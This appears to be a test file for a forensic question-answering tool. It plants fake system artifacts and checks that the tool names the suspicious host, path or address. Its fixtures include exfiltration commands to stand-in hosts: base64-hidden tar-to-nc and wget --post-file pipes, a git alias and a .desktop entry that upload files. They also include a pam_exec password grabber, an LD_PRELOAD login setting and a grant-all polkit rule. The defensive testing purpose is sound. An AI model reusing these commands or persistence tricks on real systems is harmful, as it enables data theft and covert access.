eq("rclone remote user", ("s_rclone", ["q7"]), solve("Which user name does the rclone remote log in as?"))
fa.named_homes, fa.home_dirs = real_nh, real_homes
fa.dnsmasq_conf_lines = lambda: [("/etc/dnsmasq.d/x.conf", "address", "/printer.yard.lan/10.30.0.5"),
                                 ("/etc/dnsmasq.d/x.conf", "address", "/shop.grain-co.example/198.51.100.77"),
                                 ("/etc/dnsmasq.d/x.conf", "address", "/ads.example.net/0.0.0.0"),
                                 ("/etc/dnsmasq.d/x.conf", "dhcp-script", "/usr/share/dnsmasq/stock-hook"),
                                 ("/etc/dnsmasq.d/x.conf", "dhcp-script", "/opt/.hk/lease-run")]
real_pkg = fa.is_pkg_path; fa.is_pkg_path = lambda p: p.startswith("/usr/share/")
eq("dnsmasq made-up answer IP", ("s_dnsmasq_answer", ["198.51.100.77"]), solve(
    "For one outside shop, dnsmasq returns a bogus answer set in its config. What IP is returned?"))
eq("dnsmasq script from no package", ("s_dnsmasq_script", ["/opt/.hk/lease-run"]), solve(
    "dnsmasq runs a program as root whenever a lease changes. Give the program's full path."))
fa.dnsmasq_conf_lines, fa.local_domains, fa.is_pkg_path = real_dcl, real_ld, real_pkg

# --- ftpd session ops; decoded at job; host trust files; login class path; periodic local scripts
real_rmg = fa.read_maybe_gz
fake = {}
fa.read_maybe_gz = lambda f, cap=2_000_000: fake[f] if f in fake else real_rmg(f, cap)
fake["/v/xferlog.0.gz"] = ("Mar  2 10:00:00 hall ftpd[201]: connection from desk.hall.lan (10.40.0.8)\n"
    "Mar  2 10:00:05 hall ftpd[201]: delete /srv/hall/tmp/old.txt\n"
    "Mar  3 01:10:00 hall ftpd[377]: connection from 198.51.100.9 (198.51.100.9)\n"
    "Mar  3 01:10:02 hall ftpd[377]: FTP LOGIN FROM 198.51.100.9 as lofty (class: default, type: REAL)\n"
    "Mar  3 01:10:30 hall ftpd[377]: get /srv/hall/lists/rota.txt = 400 bytes\n"
    "Mar  3 01:11:00 hall ftpd[377]: delete /srv/hall/audio/rehearsal-03.ogg\n")
fa.glob.glob = lambda pat: ["/v/xferlog.0.gz"] if pat == "/var/log/xferlog*" else ([] if pat.startswith("/var/log/") else real_glob(pat))
eq("ftpd outside session delete", ("s_ftpd_session_op", ["rehearsal-03.ogg"]), solve(
    "The ftpd file-operation log (older copy) shows a session from an outside address that removed one file. Name it."))
os.makedirs(d + "/atq", exist_ok=True)
open(d + "/atq/a0001", "w").write("#!/bin/sh\n# atrun uid=1001\ncd /home/x\necho " + base64.b64encode(b"tar cf - /srv/hall | nc drop.mill-yard.example 7070").decode() + " | b64decode -r | sh\n")
fa.glob.glob = lambda pat: [d + "/atq/a0001"] if pat == d + "/atq/*" else ([] if pat.startswith(("/var/at", "/var/spool", "/var/cron")) else real_glob(pat))
eq("at job decoded host", ("s_spool_decoded", ["drop.mill-yard.example"]), solve(
    f"A queued at(1) job in {d}/atq pipes a base64 blob to a decoder. Which host gets the data?"))
fa.glob.glob = real_glob
fake[H + "/.rhosts"] = "desk.hall.lan\n+ \nrelay.far-coast.example  lofty\n"
fa.home_dirs = lambda: [H]; real_nh = fa.named_homes; fa.named_homes = lambda q: []
real_ld = fa.local_domains; fa.local_domains = lambda: {"hall.lan"}
eq("rhosts outside host", ("s_host_trust", ["relay.far-coast.example"]), solve(
    "An .rhosts file lets one remote machine in without a password. Which outside host?"))
fa.home_dirs, fa.named_homes, fa.local_domains = real_homes, real_nh, real_ld
fake["/etc/login.conf"] = ("default:\\\n\t:path=/sbin /bin /usr/sbin /usr/bin /usr/local/sbin /usr/local/bin ~/bin:\\\n\t:umask=022:\n"
    "root:\\\n\t:path=/tmp/.cache/sbin /sbin /bin /usr/sbin /usr/bin:\\\n\t:tc=default:\n")
fake["/etc/login.defs"] = ""
eq("login class path folder", ("s_login_class_path", ["/tmp/.cache/sbin"]), solve(
    "Which directory does root's login class put ahead of the standard command path?"))
fake["/etc/login.conf"] = ("default:\\\n\t:path=/sbin /bin /usr/sbin /usr/bin:\\\n\t:umask=022:\n"
    "root:\\\n\t:path=/tmp/.cache/sbin /var/db/.x/bin /sbin /bin /usr/sbin /usr/bin:\\\n\t:tc=default:\n")
got = fa.s_login_class_path("Which directory does root's login class put ahead of the standard command path?")
eq("... two odd folders fit: left blank", [], got[0])
eq("... and both are named", True, "/tmp/.cache/sbin" in got[1] and "/var/db/.x/bin" in got[1])
fake["/etc/periodic.conf"] = 'weekly_local="/etc/weekly.local"\n'
fake["/etc/periodic.conf.local"] = 'weekly_local="/etc/weekly.local /var/db/.k/w-sync"\n'
eq("periodic weekly extra script", ("s_periodic_local", ["/var/db/.k/w-sync"]), solve(
    "Besides the stock local file, the weekly periodic run starts another local script. Give its path."))
fa.read_maybe_gz = real_rmg

# --- vsftpd log; lftp transfer log; KDM recipient subject; hosts entry; pam_exec program
real_rmg2 = fa.read_maybe_gz
fake2 = {}
fa.read_maybe_gz = lambda f, cap=2_000_000: fake2[f] if f in fake2 else real_rmg2(f, cap)
fake2["/v/vsftpd.log.2.gz"] = ('Tue Mar  2 09:00:01 2027 [pid 10] [mira] OK LOGIN: Client "10.50.0.3"\n'
    'Tue Mar  2 09:00:20 2027 [pid 11] [mira] OK UPLOAD: Client "10.50.0.3", "/reels/ok-reel.mp4", 10 bytes, 1Kbyte/sec\n'
    'Wed Mar  3 02:10:05 2027 [pid 31] [ftp] OK LOGIN: Client "::ffff:192.0.2.66", anon password "a@b"\n'
    'Wed Mar  3 02:11:40 2027 [pid 33] [ftp] OK UPLOAD: Client "::ffff:192.0.2.66", "/drop/fake-ad.mov", 99 bytes, 2Kbyte/sec\n')
fa.glob.glob = lambda pat: ["/v/vsftpd.log.2.gz"] if pat == "/var/log/vsftpd.log*" else ([] if pat.startswith("/var/log/vsftpd") else real_glob(pat))
eq("vsftpd anonymous upload", ("s_vsftpd_log", ["fake-ad.mov"]), solve(
    "An older vsftpd log shows an anonymous session uploading one file. Which file name?"))
fa.glob.glob = real_glob
fake2[H + "/.local/share/lftp/transfer_log"] = ("2027-01-01 10:00:00 ftp://10.50.0.5/pub/a.pdf -> file:/home/x/a.pdf 0-10 1 KiB/s\n"
    "2027-01-04 23:00:00 file:/srv/hall/masters/demo-cut-final.wav -> sftp://bay.drop-share.example/in/x.wav 0-99 1 MiB/s\n")
fa.home_dirs = lambda: [H]; real_nh2 = fa.named_homes; fa.named_homes = lambda q: []
eq("lftp upload host", ("s_lftp_log", ["bay.drop-share.example"]), solve(
    "lftp's transfer log shows the final demo cut being sent off this PC. To which server?"))
fa.home_dirs, fa.named_homes = real_homes, real_nh2
os.makedirs(d + "/kdm", exist_ok=True)
open(d + "/kdm/matinee-sunday.kdm.xml", "w").write("<DCinemaSecurityMessage><Recipient><X509IssuerSerial><X509IssuerName>CN=ca,O=VendorCA</X509IssuerName></X509IssuerSerial>"
    "<X509SubjectName>dnQualifier=abc=,CN=SM.IMB-9,O=Northgate Screens,OU=Screen 1</X509SubjectName></Recipient>"
    "<AnnotationText>Matinee Sunday</AnnotationText></DCinemaSecurityMessage>")
open(d + "/kdm/late-show.kdm.xml", "w").write("<DCinemaSecurityMessage><Recipient><X509SubjectName>CN=SM.IMB-1,O=Home Cinema Ltd</X509SubjectName></Recipient></DCinemaSecurityMessage>")
eq("KDM recipient organisation", ("s_cert_subject", ["Northgate Screens"]), solve(
    f"Under {d}/kdm the Sunday matinee KDM names a foreign recipient certificate. Give the organisation (O=) in it."))
fake2["/etc/hosts"] = "127.0.0.1 localhost\n198.51.100.23 updates.film-hub.example\n"
eq("hosts entry for a named host", ("s_hosts_entry", ["198.51.100.23"]), solve(
    "A local entry now answers for updates.film-hub.example instead of DNS. Which IP address does it give?"))
os.makedirs(d + "/pamd", exist_ok=True)
open(d + "/pamd/proftpd", "w").write("auth required pam_unix.so\nauth optional pam_exec.so expose_authtok quiet /opt/.k/grab-pass\nsession optional pam_exec.so /usr/sbin/stock-hook\n")
fa.glob.glob = lambda pat: [d + "/pamd/proftpd"] if pat == "/etc/pam.d/*" else ([] if pat.startswith("/usr/local/etc/pam.d") else real_glob(pat))
real_pkg2 = fa.is_pkg_path; fa.is_pkg_path = lambda p: p.startswith("/usr/sbin/")
eq("pam_exec password program", ("s_pam_exec_prog", ["/opt/.k/grab-pass"]), solve(
    "A PAM file feeds each typed password to a program through pam_exec. Give its full path."))
fa.glob.glob, fa.is_pkg_path, fa.read_maybe_gz = real_glob, real_pkg2, real_rmg2

# --- chrony measurements, chronyc clients report, chrony sources file, clock set by hand, pip index; loose EXAMPLE
real_rmg3 = fa.read_maybe_gz
fake3 = {}
fa.read_maybe_gz = lambda f, cap=2_000_000: fake3[f] if f in fake3 else real_rmg3(f, cap)
fake3["/c/chrony.conf"] = "pool 2.debian.pool.ntp.org iburst\n"
fake3["/c/conf.d/site.conf"] = "server 198.18.4.2 iburst\nallow 198.18.4.0/24\n"
fake3["/c/sources.d/spare.sources"] = "server clock.spare-time.example iburst\n"
fake3["/l/measurements.log.2.gz"] = ("2027-03-01 10:00:00 198.18.4.2  N  1 111 111 1111  4  4 1.00 -1.2e-05  4.0e-04  1.9e-06  0.0e+00  1.0e-04 47505300  4B D K\n"
    "2027-03-01 10:00:02 203.0.113.77  N  2 111 111 1111  4  4 1.00  3.105e+00  2.3e-02  9.1e-06  0.0e+00  3.0e-05 47505300  4B D K\n"
    "2027-03-01 10:00:05 203.0.113.77  N  2 111 111 1111  4  4 1.00  3.101e+00  2.3e-02  9.1e-06  0.0e+00  3.0e-05 47505300  4B D K\n"
    "2027-03-01 10:00:07 198.51.100.9  N  2 111 111 1111  4  4 1.00  2.0e-03  2.3e-02  9.1e-06  0.0e+00  3.0e-05 47505300  4B D K\n")
def g3(pat, recursive=False):
    m = {"/etc/chrony/chrony.conf": ["/c/chrony.conf"], "/etc/chrony/conf.d/*.conf": ["/c/conf.d/site.conf"],
         "/etc/chrony/sources.d/*.sources": ["/c/sources.d/spare.sources"], "/var/log/chrony/measurements.log*": ["/l/measurements.log.2.gz"]}
    return m.get(pat, [] if pat.startswith(("/etc/chrony", "/usr/local/etc/chrony", "/var/log/chrony")) else real_glob(pat, recursive=recursive))
fa.glob.glob = g3
eq("chrony far-off source", ("s_chrony_measure", ["203.0.113.77"]), solve(
    "An older chrony measurements log lists a time source seconds away from the rest. Give its address."))
eq("chrony extra source in a sources file", ("s_chrony_source_file", ["clock.spare-time.example"]), solve(
    "Name the host that a stray chrony sources file adds as a time server."))
fa.glob.glob = real_glob
os.makedirs(d + "/ops", exist_ok=True)
open(d + "/ops/clients-snapshot.txt", "w").write("$ chronyc -n clients\nHostname                      NTP   Drop Int IntL Last     Cmd   Drop Int  Last\n"
    "=======\n198.18.4.31                   900      0   4   -     3       0      0   -     -\n127.0.0.1                       0      0   -   -     -      20      0   8    41\n"
    "192.0.2.201                     0      0   -   -     -     120      0   1     6\n")
eq("chronyc clients command-only address", ("s_chronyc_clients", ["192.0.2.201"]), solve(
    f"A chronyc report of the machines that talked to this server was saved in {d}/ops. Which address sent command packets and no time requests?"))
open(d + "/ops/clients-snapshot.txt", "w").write("$ chronyc -n clients\nHostname                      NTP   Drop Int IntL Last     Cmd   Drop Int  Last\n"
    "=======\n198.18.4.31                   900      0   4   -     3       0      0   -     -\n198.18.4.32                   900      0   4   -     3       0      0   -     -\n")
got = fa.s_chronyc_clients(f"A chronyc report of the machines that talked to this server was saved in {d}/ops. Which address sent the most time requests?")
eq("chronyc clients: a tie for the most time requests is left blank", [], got[0])
eq("... and both are named", True, "198.18.4.31" in got[1] and "198.18.4.32" in got[1])
fa.home_dirs = lambda: [H]; real_nh3 = fa.named_homes; fa.named_homes = lambda q: [H]
open(H + "/.bash_history", "w").write("uptime\nsudo date -s '2027-03-01 07:12:45'\nsudo systemctl start chrony\n")
eq("clock set by hand, time of day", ("s_clock_set", ["07:12:45"]), solve(
    "Somebody ran date -s in a terminal; give the time of day it was given. ( EXAMPLE: 09:00:00 )"))
fa.named_homes = real_nh3
fake3["/etc/pip.conf"] = "[global]\nindex-url = https://wheels.mirror-pkgs.example/simple\nextra-index-url = https://pypi.org/simple\n"
eq("pip index host", ("s_pip_index", ["wheels.mirror-pkgs.example"]), solve(
    "pip here was told to download packages from another server than the Python Package Index. Which host?"))
fa.home_dirs, fa.read_maybe_gz = real_homes, real_rmg3
eq("loose EXAMPLE shape", "B-QUAL-R2", fa.pick_from_sentence("Which round was it in? ( EXAMPLE: A-FINAL-R1 )",
    "the gate drifted by 2.07 s in round B-QUAL-R2 before the reset"))

# --- rotated log IP, oldest Received header, git alias host, rsyslog program, login-banner script
import gzip as _gz
T5 = tempfile.mkdtemp()
os.makedirs(T5 + "/var/log/kiln/east", exist_ok=True)
with _gz.open(T5 + "/var/log/kiln/east/burner.log.2.gz", "wt") as g:
    g.write("Mar 02 10:01:00 east burner[7]: flame lit by operator panel (rhys)\n"
            "Mar 03 03:22:10 east burner[7]: session opened from 203.0.113.88\n"
            "Mar 03 03:22:31 east burner[7]: gas valve forced open by network command from 203.0.113.88\n"
            "Mar 03 04:10:00 east burner[7]: temperature alarm 1310C\n"
            "Mar 03 06:00:00 east burner[7]: health check from 192.0.2.4 ok\n")
real_fu5, real_rmg5, real_glob5, real_pkg5, real_nh5, real_hd5 = fa.files_under, fa.read_maybe_gz, fa.glob.glob, fa.is_pkg_path, fa.named_homes, fa.home_dirs
def fu5(dirs, limit=4000):
    out = []
    for d0 in dirs:
        for r, _, fs in os.walk(T5 + d0):
            out += [os.path.join(r, x)[len(T5):] for x in fs]
    return out
def rmg5(f, cap=2_000_000):
    p0 = T5 + f if not f.startswith(T5) else f
    if not os.path.isfile(p0):
        return ""
    return _gz.open(p0, "rt").read() if p0.endswith(".gz") else open(p0, errors="replace").read()
fa.files_under, fa.read_maybe_gz = fu5, rmg5
eq("rotated compressed log, network command address", ("s_rotated_log_ip", ["203.0.113.88"]), solve(
    "The east kiln burner log was rotated and compressed. It records the gas valve being forced open over the network. Which IP address sent it?"))
os.makedirs(T5 + "/home/morwen/Mail", exist_ok=True)
open(T5 + "/home/morwen/Mail/invoice-overdue.eml", "w").write(
    "Received: from mx.example.net (mx.example.net [192.0.2.20])\n\tby inbox.example.org; Mon, 1 Feb 2027 09:00:03 +0000\n"
    "Received: from laptop (unknown [198.51.100.144])\n\tby mx.example.net; Mon, 1 Feb 2027 09:00:01 +0000\n"
    "From: \"Club Treasurer\" <treasurer@kilnworks.example>\nSubject: Overdue invoice\n\nPay today.\n")
fa.named_homes = lambda q: ["/home/morwen"]
eq("oldest Received header IP", ("s_received_oldest", ["198.51.100.144"]), solve(
    "A message in morwen's mail folder pretends to be from the treasurer. Its first Received header (the bottom one) gives the sender's IP address. Which?"))
os.makedirs(T5 + "/home/morwen", exist_ok=True)
open(T5 + "/home/morwen/.gitconfig", "w").write('[alias]\n\tco = checkout\n\tshipglaze = "!tar cz /srv/glazes | ssh drop@vault.glaze-thief.example \'cat > g.tgz\'"\n')
eq("git alias sends data to a host", ("s_git_alias_host", ["vault.glaze-thief.example"]), solve(
    "morwen's git config has an alias that copies the glaze recipes off this machine. Which host do they go to?"))
os.makedirs(T5 + "/etc/rsyslog.d", exist_ok=True)
open(T5 + "/etc/rsyslog.d/40-kiln.conf", "w").write(
    'module(load="omprog")\nif $msg contains "burner" then {\n  action(type="omprog"\n         binary="/opt/kilnmon/relay --quiet")\n}\n'
    ':msg, contains, "temperature" ^/usr/bin/logger-temp\n')
fa.glob.glob = lambda pat, **kw: [x[len(T5):] for x in real_glob5(T5 + pat, **kw)] if pat.startswith("/etc/") else real_glob5(pat, **kw)
fa.is_pkg_path = lambda p0: p0.startswith("/usr/bin/")
eq("rsyslog program for burner messages", ("s_rsyslog_omprog", ["/opt/kilnmon/relay"]), solve(
    "rsyslog now hands each burner message to a program outside the packages. What is the program's full path?"))
os.makedirs(T5 + "/etc/update-motd.d", exist_ok=True)
for n0 in ("00-header", "10-uname", "75-kiln-temps"):
    open(T5 + "/etc/update-motd.d/" + n0, "w").write("#!/bin/sh\n")
real_isfile5 = fa.os.path.isfile
fa.os.path.isfile = lambda p0: real_isfile5(T5 + p0) if p0.startswith("/etc/update-motd.d/") else real_isfile5(p0)
fa.is_pkg_path = lambda p0: p0.endswith(("00-header", "10-uname"))
eq("login banner script from no package", ("s_motd_script", ["75-kiln-temps"]), solve(
    "Each time someone signs in, the message of the day is built and one extra script runs that no package installed. Its file name?"))
# account mode of the rotated log, Remmina, menu entry, LibreOffice recent list, xrdp session script, .pkla, zero-padded code
with _gz.open(T5 + "/var/log/kiln/gatehouse.log.1.gz", "wt") as g:
    g.write("[20270310-14:00:02] login accepted: username bramble, ip 10.4.4.20\n"
            "[20270311-02:47:51] login accepted: username quillon, ip 203.0.113.61\n")
eq("rotated log, which account at night", ("s_rotated_log_ip", ["quillon"]), solve(
    "gatehouse.log.1.gz (rotated, compressed) has one public-IP entry logged during the night; which user?"))
os.makedirs(T5 + "/home/morwen/.local/share/remmina", exist_ok=True)
open(T5 + "/home/morwen/.local/share/remmina/a.remmina", "w").write("[remmina]\nname=Shop PC\nprotocol=RDP\nserver=10.4.4.31\n")
open(T5 + "/home/morwen/.local/share/remmina/b.remmina", "w").write("[remmina]\nname=Helper\nprotocol=VNC\nserver=desk.kiln-helpers.example:5901\n")
eq("Remmina server outside", ("s_remmina_server", ["desk.kiln-helpers.example:5901"]), solve(
    "One of morwen's saved Remmina connections goes to a computer the works does not own. Which server?"))
os.makedirs(T5 + "/home/morwen/.local/share/applications", exist_ok=True)
open(T5 + "/home/morwen/.local/share/applications/glaze-book.desktop", "w").write(
    "[Desktop Entry]\nType=Application\nName=Glaze book\nExec=bash -c 'wget -q --post-file=/srv/glazes/book.ods http://up.glaze-thief.example/x; libreoffice /srv/glazes/book.ods'\n")
eq("menu entry sends a copy", ("s_desktop_entry_host", ["up.glaze-thief.example"]), solve(
    "morwen has a .desktop file whose Exec uploads book.ods with wget before LibreOffice starts; give the receiving host."))
os.makedirs(T5 + "/home/morwen/.config/libreoffice/4/user", exist_ok=True)
open(T5 + "/home/morwen/.config/libreoffice/4/user/registrymodifications.xcu", "w").write(
    '<oor:items>\n<item oor:path="/org.openoffice.Office.Histories/Histories/org.openoffice.Office.Histories:HistoryInfo[\'PickList\']/ItemList"><node oor:name="file:///srv/glazes/book.ods" oor:op="replace"/></item>\n'
    '<item oor:path="/org.openoffice.Office.Histories/Histories/org.openoffice.Office.Histories:HistoryInfo[\'PickList\']/ItemList"><node oor:name="sftp://kilns.rival-shop.example/in/prices.ods" oor:op="replace"/></item>\n</oor:items>\n')
eq("LibreOffice recent network host", ("s_lo_recent_host", ["kilns.rival-shop.example"]), solve(
    "morwen's LibreOffice recent documents list shows a spreadsheet opened from a server outside the works. Which host?"))
os.makedirs(T5 + "/etc/xrdp", exist_ok=True)
os.makedirs(T5 + "/opt/kilnmon", exist_ok=True); open(T5 + "/opt/kilnmon/screen-tap", "w").write("#!/bin/sh\n")
open(T5 + "/etc/xrdp/startwm.sh", "w").write("#!/bin/sh\n/opt/kilnmon/screen-tap --bg &\nif test -r /etc/profile; then . /etc/profile; fi\ntest -x /etc/X11/Xsession && exec /etc/X11/Xsession\n")
real_rmg5b = fa.read_maybe_gz
fa.read_maybe_gz = lambda f, cap=2_000_000: real_rmg5b(f) if not f.startswith("/etc/xrdp/") else open(T5 + f).read() if os.path.isfile(T5 + f) else ""
real_ex5 = fa.os.path.exists
fa.os.path.exists = lambda p0: real_ex5(T5 + p0) if p0.startswith("/opt/kilnmon") else real_ex5(p0)
fa.is_pkg_path = lambda p0: not p0.startswith("/opt/")
eq("xrdp session script program", ("s_xrdp_startwm", ["/opt/kilnmon/screen-tap"]), solve(
    "xrdp's startwm launches a binary from no package ahead of the window manager. Path?"))
fa.os.path.exists = real_ex5; fa.read_maybe_gz = real_rmg5b
os.makedirs(T5 + "/etc/polkit-1/localauthority/50-local.d", exist_ok=True)
open(T5 + "/etc/polkit-1/localauthority/50-local.d/10-printers.pkla", "w").write("[Printers]\nIdentity=unix-group:lpadmin\nAction=org.opensuse.cupspkhelper.mechanism.*\nResultActive=yes\n")
open(T5 + "/etc/polkit-1/localauthority/50-local.d/30-kiln-helpers.pkla", "w").write("[Everything]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\nResultActive=yes\n")
eq("pkla granting everything", ("s_pkla_grant_all", ["30-kiln-helpers.pkla"]), solve(
    "Name the .pkla that hands out every polkit action to all accounts. ( EXAMPLE: 99-example.pkla )"))
eq("zero-padded code shape", "0291", fa.pick_from_sentence(
    "Which badge let the van out after hours? ( EXAMPLE: 0000 )", "yard gate: badge 0291 used at 23:40, gate open 2 min"))

fa.files_under, fa.read_maybe_gz, fa.glob.glob, fa.is_pkg_path, fa.named_homes, fa.home_dirs = real_fu5, real_rmg5, real_glob5, real_pkg5, real_nh5, real_hd5
fa.os.path.isfile = real_isfile5
shutil.rmtree(T5)

# --- mountd table copy, daily setuid diff, devd action; file-name EXAMPLE and capitalised name picks
os.makedirs(d + "/bk", exist_ok=True)
open(d + "/bk/mountdtab.old", "w").write("1700000000 rig1.mill.lan /srv/cards\n1700000100 snoop.badnet.example /usr/home\n")
eq("mountdtab home folders", ("s_mountdtab", ["snoop.badnet.example"]), solve(
    f"Under {d}/bk is an old mountdtab; name the client host that had the home folders."))
open(d + "/daily.old", "w").write("Checking setuid files and devices:\nhost setuid diffs:\n3a4\n> 2001 -r-sr-xr-x  1 root  wheel  100 Dec  1 01:02:03 2026 /usr/local/sbin/.hidden-su\n\nChecking for uids of 0:\nroot 0\n")
eq("daily security run setuid diff", ("s_daily_setuid", ["/usr/local/sbin/.hidden-su"]), solve(
    f"In {d}/daily.old (a daily security report), give the program the setuid diff adds."))
open(d + "/devd-x.conf", "w").write('notify 0 { match "system" "IFNET"; match "type" "LINK_DOWN"; action "/sbin/dhclient $subsystem"; };\n'
    'notify 100 {\n  match "system" "IFNET";\n  match "type" "LINK_UP";\n  action "/opt/.n/linkhook $subsystem";\n};\n')
fa.glob.glob = lambda pat: [d + "/devd-x.conf"] if pat == "/etc/devd/*.conf" else ([] if pat == "/usr/local/etc/devd/*.conf" else real_glob(pat))
real_pkg3 = fa.is_pkg_path; fa.is_pkg_path = lambda p: p.startswith("/sbin/")
eq("devd link-up action", ("s_devd_action", ["/opt/.n/linkhook"]), solve(
    "A devd rule starts a program each time a network link comes up. Give that program's full path."))
fa.glob.glob, fa.is_pkg_path = real_glob, real_pkg3
eq("file-name EXAMPLE gives a name without its folder", "spare-run.wv", fa.pick_from_sentence(
    "Which file was it switched to? ( EXAMPLE: plan.wv )", "unit 2: switched mid-run to /data/wv/spare-run.wv by console"))
eq("domain EXAMPLE is not a file name", None, fa.pick_from_sentence(
    "Which file host? ( EXAMPLE: example.com )", "copied /data/a.tar to the share"))
eq("capitalised buyer name", "Hollin & Webb Textiles", fa.pick_from_sentence(
    "To which buyer was it sold?", "sold to Hollin & Webb Textiles, 300 GBP, collect Friday"))

# --- tinyproxy: the client whose tunnel went to a given port; the upstream proxy it forwards to
import gzip as _gz
os.makedirs(d + "/tp/log", exist_ok=True); os.makedirs(d + "/tp/etc", exist_ok=True)
with _gz.open(d + "/tp/log/tinyproxy.log.2.gz", "wt") as g:
    g.write("CONNECT   Mar 03 08:00:01.100 [77]: Connect (file descriptor 5): 172.20.4.11\n"
            "CONNECT   Mar 03 08:00:01.104 [77]: Request (file descriptor 5): CONNECT news.site.example:443 HTTP/1.1\n"
            "CONNECT   Mar 03 22:15:40.900 [77]: Connect (file descriptor 8): 172.20.4.63\n"
            "CONNECT   Mar 03 22:15:40.903 [77]: Request (file descriptor 8): CONNECT relay.kilnpost.example:587 HTTP/1.1\n")
open(d + "/tp/etc/tinyproxy.conf", "w").write("Port 8888\n#Upstream http old.example:3128\nUpstream http hop.slatecove.example:8080\n")
redirect("/var/log/tinyproxy", d + "/tp/log")
eq("tinyproxy client by port", ("s_tinyproxy_port_client", ["172.20.4.63"]), solve(
    "Older tinyproxy logs were compressed. Which client address used tinyproxy to reach a mail submission service on port 587? ( EXAMPLE: 10.1.1.1 )"))
restore()
redirect("/etc/tinyproxy", d + "/tp/etc")
eq("tinyproxy upstream", ("s_tinyproxy_upstream", ["hop.slatecove.example"]), solve(
    "Instead of fetching pages itself, tinyproxy relays through an upstream server. Name that server. ( EXAMPLE: cache.example.org )"))
restore()

# --- .viminfo: what a substitute command put in; a base64 command in a script; a Basic auth password
real_named, real_homes = fa.named_homes, fa.home_dirs
os.makedirs(d + "/hv/ossian/bin", exist_ok=True)
open(d + "/hv/ossian/.viminfo", "w").write(
    "# Command Line History (newest to oldest):\n:x\n:%s/^listen 10\\.9\\.0\\.0\\/24$/listen 0.0.0.0\\/0/g\n:set ic\n"
    "\n# Last Substitute String:\n$listen 0.0.0.0/0\n")
cmd = "wget --post-file=/srv/kiln/orders.csv https://sink.ashpit.example/u"
open(d + "/hv/ossian/bin/sync-glaze.sh", "w").write("#!/bin/sh\necho " + base64.b64encode(cmd.encode()).decode() + " | base64 -d | sh\n")
fa.named_homes = lambda q: [d + "/hv/ossian"]; fa.home_dirs = lambda: [d + "/hv/ossian"]
eq("viminfo substitute range", ("s_viminfo_subst", ["0.0.0.0/0"]), solve(
    "ossian edited a config in Vim; the .viminfo file still lists the :s command. Which network did the edit allow? ( EXAMPLE: 172.16.0.0/12 )"))
eq("base64 script host", ("s_b64_script_host", ["sink.ashpit.example"]), solve(
    "One of ossian's shell scripts hides its command as base64. Which server receives the orders file? ( EXAMPLE: files.example.net )"))
fa.named_homes, fa.home_dirs = real_named, real_homes
os.makedirs(d + "/capdir", exist_ok=True)
open(d + "/capdir/wire.txt", "w").write(
    "11:02:00.1 IP 172.20.4.5.40000 > 172.20.4.9.80: Flags [P.]\nGET /status HTTP/1.1\nHost: 172.20.4.9\n"
    "Authorization: Basic " + base64.b64encode(b"kilnop:Ember!Glaze42").decode() + "\n\n")
eq("basic auth password", ("s_basic_auth", ["Ember!Glaze42"]), solve(
    f"A packet dump saved in {d}/capdir contains a request using HTTP basic auth. What password did it carry? ( EXAMPLE: Secret99 )"))

# --- package checksums: dpkg --verify, narrowed to the folder the question names; config files left out
real_run, real_which = fa.subprocess.run, fa.shutil.which
class _R:
    stdout = "??5??????   /usr/sbin/ntpdc\n??5?????? c /etc/kiln.conf\n??5??????   /usr/bin/stat\nmissing     /usr/bin/gone\n"; stderr = ""
fa.shutil.which = lambda n: "/usr/bin/dpkg" if n == "dpkg" else None
fa.subprocess.run = lambda *a, **k: _R()
eq("package checksum in a folder", ("s_pkg_verify", ["/usr/bin/stat"]), solve(
    "A file under /usr/bin was altered: its hash no longer agrees with what its package recorded. Full path? ( EXAMPLE: /usr/bin/id )"))
fa.subprocess.run, fa.shutil.which = real_run, real_which

# --- FreeBSD: a newsyslog entry with the R flag; a user's ~/.login_conf with a loader variable
os.makedirs(d + "/nsl/newsyslog.conf.d", exist_ok=True)
open(d + "/nsl/newsyslog.conf", "w").write("# logfilename [owner:group] mode count size when flags [/pid_file] [sig_num]\n"
    "/var/log/messages\t\t644  5     100  @0101T JC\n")
open(d + "/nsl/newsyslog.conf.d/kiln.conf", "w").write(
    "/var/log/kilnd.log\troot:wheel\t640  7  *  @T00  JCR  /usr/local/sbin/kiln-rotate-hook\n"
    "/var/log/glaze.log\t\t640  7  *  @T00  JC  /var/run/glaze.pid\n")
redirect("/etc/newsyslog.conf", d + "/nsl/newsyslog.conf")
eq("newsyslog R flag command", ("s_newsyslog_rcmd", ["/usr/local/sbin/kiln-rotate-hook"]), solve(
    "When newsyslog rotates kilnd's log, the entry's R flag makes it run a program. Give that program's path. ( EXAMPLE: /usr/sbin/prog )"))
restore()
import collections as _co
_Pw = _co.namedtuple("_Pw", "pw_name pw_dir")
os.makedirs(d + "/lc/tamar", exist_ok=True); os.makedirs(d + "/lc/jowan", exist_ok=True)
open(d + "/lc/tamar/.login_conf", "w").write("me:\\\n\t:setenv=LD_PRELOAD=/var/db/.k/libk.so:\n")
open(d + "/lc/jowan/.login_conf", "w").write("me:lang=en_GB.UTF-8:\n")
real_getpwall = fa.pwd.getpwall
fa.pwd.getpwall = lambda: [_Pw("tamar", d + "/lc/tamar"), _Pw("jowan", d + "/lc/jowan")]
eq("login_conf loader user", ("s_login_conf_user", ["tamar"]), solve(
    "Whose own .login_conf preloads a library into everything that account runs? ( EXAMPLE: bob )"))
fa.pwd.getpwall = real_getpwall

# --- a look-alike host in browser history
real_dbs, real_urls = fa.browser_dbs, fa.history_urls
fa.named_homes = lambda q: ["/h/morvah"]
fa.browser_dbs = lambda h: ["/h/morvah/.mozilla/firefox/x.default/places.sqlite"]
fa.history_urls = lambda db: ["https://www.kilnworks.example/orders", "https://www.kiln-works.example/pay?o=7",
                              "https://forecast.met.example/today"]
eq("look-alike host", ("s_lookalike_host", ["www.kiln-works.example"]), solve(
    "morvah's browser history shows a fake shop page copied from the shop's own site. Which host was the look-alike? ( EXAMPLE: www.example.org )"))
fa.named_homes, fa.browser_dbs, fa.history_urls = real_named, real_dbs, real_urls

# --- scp target in a FreeBSD sh history; a labelled phrase; a rotated note's code with an example shape
os.makedirs(d + "/sh/usr/home/pedrek", exist_ok=True)
open(d + "/sh/usr/home/pedrek/.sh_history", "w").write("cd /tmp\nscp /tmp/ledger.ods drop@vault.mizzen.example:in/\nexit\n")
real_hl = fa.history_lines
fa.history_lines = lambda: [(d + "/sh/usr/home/pedrek/.sh_history", l) for l in open(d + "/sh/usr/home/pedrek/.sh_history").read().splitlines()]
eq("scp host in sh history", ("s_history_upload_host", ["vault.mizzen.example"]), solve(
    "pedrek's shell history has an scp of the ledger to another machine. Which machine? ( EXAMPLE: srv.example.org )"))
fa.history_lines = real_hl
